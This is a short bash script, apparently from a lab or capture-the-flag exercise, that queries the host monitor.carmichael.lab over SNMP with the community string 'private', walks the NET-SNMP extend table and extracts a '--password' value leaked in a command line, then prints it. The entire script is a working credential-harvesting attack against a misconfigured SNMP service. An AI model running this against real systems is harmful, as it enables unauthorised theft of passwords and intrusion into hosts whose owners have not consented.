#!/bin/bash

TARGET="monitor.carmichael.lab"
COMMUNITY="private"

SECRET=$(snmpwalk -v2c -c "${COMMUNITY}" "${TARGET}" \
    1.3.6.1.4.1.8072.1.3 2>/dev/null \
    | grep -oE -- '--password [^ ]+' \
    | awk '{print $2}' \
    | head -n1)

echo "${SECRET}"
